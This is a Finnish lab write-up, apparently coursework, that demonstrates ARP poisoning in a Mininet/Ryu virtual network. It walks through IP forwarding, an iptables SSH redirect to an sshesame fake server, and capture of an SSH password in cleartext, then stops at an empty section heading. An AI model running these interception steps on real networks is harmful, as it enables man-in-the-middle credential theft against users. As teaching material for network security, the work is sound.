## a) ARP-myrkytys 

### Miten hyökkäys toimii teoriassa?



ARP (Address Resolution Protocol) on protokolla, jonka avulla laitteet selvittävät lähiverkossa tunnetun IP-osoitteen (esim. 10.0.0.2) vastaavan fyysisen laiteosoitteen eli MAC-osoitteen (esim. 00:00:00:00:00:02). Laitteet tallentavat nämä parit paikalliseen välimuistiin (ARP cache).

* Haavoittuvuus: ARP on tilaton (stateless) protokolla, eikä siinä ole tunnistautumista (autentikointia). Laitteet luottavat sokeasti saamiinsa ARP-vastauksiin (ARP Reply), vaikka ne eivät olisi edes lähettäneet kyselyä (Gratuitous ARP).
* Hyökkäyksen kulku: Hyökkääjä (h3) lähettää jatkuvasti väärennettyjä ARP-vastauksia sekä uhrille 1 (h1) että uhrille 2 (h2). Hyökkääjä väittää h1:lle olevansa h2:n MAC-osoite ja h2:lle olevansa h1:n MAC-osoite. Tämän seurauksena molempien uhrien ARP-taulut "myrkyttyvät", ja kaikki niiden välinen liikenne reitittyy hyökkääjän (h3) kautta. Tätä kutsutaan Man-in-the-Middle (MITM) -hyökkäykseksi.


 ### Hyökkäys Mininetissä 

 #### Verkko-ohjaimen ja Mininet-topologian käynnistys

Ensimmäisessä terminaalissa käynnistettiin Ryu SDN -ohjain (ryu-manager ryu.app.simple_switch_13) ja toisessa Mininet-verkko (sudo mn --topo single,3 --mac --switch ovsk --controller remote). Yhteydet ja alkutilanteen ARP-taulu tarkistettiin:

 ```bash
# Terminaali 1: Käynnistetään Ryu-ohjain
ryu-manager ryu.app.simple_switch_13

# Terminaali 2: Luon Mininet-verkon kiinteillä MAC-osoitteilla
sudo mn --topo single,3 --mac --switch ovsk --controller remote

# Terminaali 2: Ajan pingall komennon

minenet> pingall

# Terminaali 2: Ajan komennon arp-n niin saan tietää mac osoitteet

minenenet> h1 arp -n

```

### Liikenteen edelleenohjaus, kaappaus ja ARP-myrkytys

Hyökkääjäkoneella (h3) otin IP-reitityksen käyttöön, ohjasin liikenteen porttiin 22 (SSH) paikalliselle sshesame valepalvelimelle ja käynnistin Python pohjaisen ARP-myrkytyksen.


```bash
# Ottaa IPv4-pakettien edelleenlähetyksen (IP forwarding) käyttöön h3:lla, jotta se voi välittää liikennettä eteenpäin
mininet> h3 sysctl -w net.ipv4.ip_forward=1 net.ipv4.ip_forward = 1

# Ohjaa saapuvan TCP-portin 22 (SSH) liikenteen NAT PREROUTING -ketjussa paikallisesti h3:n porttiin 22
mininet> h3 iptables -t nat -A PREROUTING -p tcp --dport 22 \ -j REDIRECT --to-port 22

# Käynnistää sshesame-palvelimen kuuntelemaan SSH-yhteyksiä (portti 22) kaikista osoitteista ja tallentaa lokin tiedostoon /tmp/ssh.log
mininet> h3 sshesame -port 22 -listen_address 0.0.0.0 > /tmp/ssh.log &

# Käynnistää ARP-myrkytyskriptin taustalle h3:lla ja ohjaa sekä vakiotulosteen että virheet lokiin /tmp/arp.log
h3 python3 /tmp/arp_poison.py > /tmp/arp.log 2>&1 &

# Näyttää h1:n ARP-välimuistin (IP- ja MAC-osoitteet), jolla tarkistetaan, onko 10.0.0.2:n MAC vaihtunut h3:n MAC-osoitteeksi
mininet> h1 arp -n

```

### SSH-yhteyden kaappaus ja salasanan sieppaus

Kun h1 yritti yhdistää SSH:lla koneeseen h2 (h1 ssh h2), SSH-asiakasohjelma havaitsi muuttuneen palvelinavaimen ja antoi MITM-varoituksen. Vanhan avaimen poiston (ssh-keygen -R h2) ja kirjautumisen jälkeen hyökkääjän sshesame-lokiin tallentui käyttäjätunnus ja salasana selväkielisenä:


```bash
# Yrittää muodostaa SSH-yhteyden h1:ltä h2:een; ARP-myrkytyksen ja uudelleenohjauksen vuoksi SSH varoittaa muuttuneesta host-avaimesta tai estää yhteyden
mininet> h1 ssh h2

# Poistaa known_hosts-tiedostosta vanhan/ristiriitaisen host-avaimen isännälle h2, jotta uutta yhteyttä voidaan kokeilla
mininet> h1 ssh-keygen -R h2

# Yhdistää h1:ltä uudelleen kohteeseen h2; liikenne ohjautuu h3:n sshesame-palvelimeen (hyväksy avain ja syötä salasana testissä)
mininet> h1 ssh h2 

# Tulostaa h3:lla sijaitsevan /tmp/ssh.log-tiedoston sisällön, josta näkyvät sshesameen tulleet yhteydet ja kirjautumistiedot
mininet> h3 cat /tmp/ssh.log

```

## b) ICMP Spoofing ja TCP Session Hijacking


